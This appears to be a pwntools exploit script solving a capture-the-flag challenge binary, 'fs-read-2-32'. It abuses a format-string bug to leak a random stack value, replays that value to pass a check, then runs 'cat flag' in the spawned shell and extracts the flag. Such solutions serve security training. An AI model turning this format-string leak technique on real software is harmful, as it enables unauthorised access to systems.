from pwn import *
import re

elf = ELF('fs-read-2-32')
io = elf.process()

# (ebp-0x10 - esp+4) / 4 to reach the random value
io.sendlineafter(b"first:", b"%150$p")

# leak the random value
io.recvuntil(b"Hello 0x")
leak = io.recvline().strip().decode()

# payload
io.sendline(leak.encode())

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
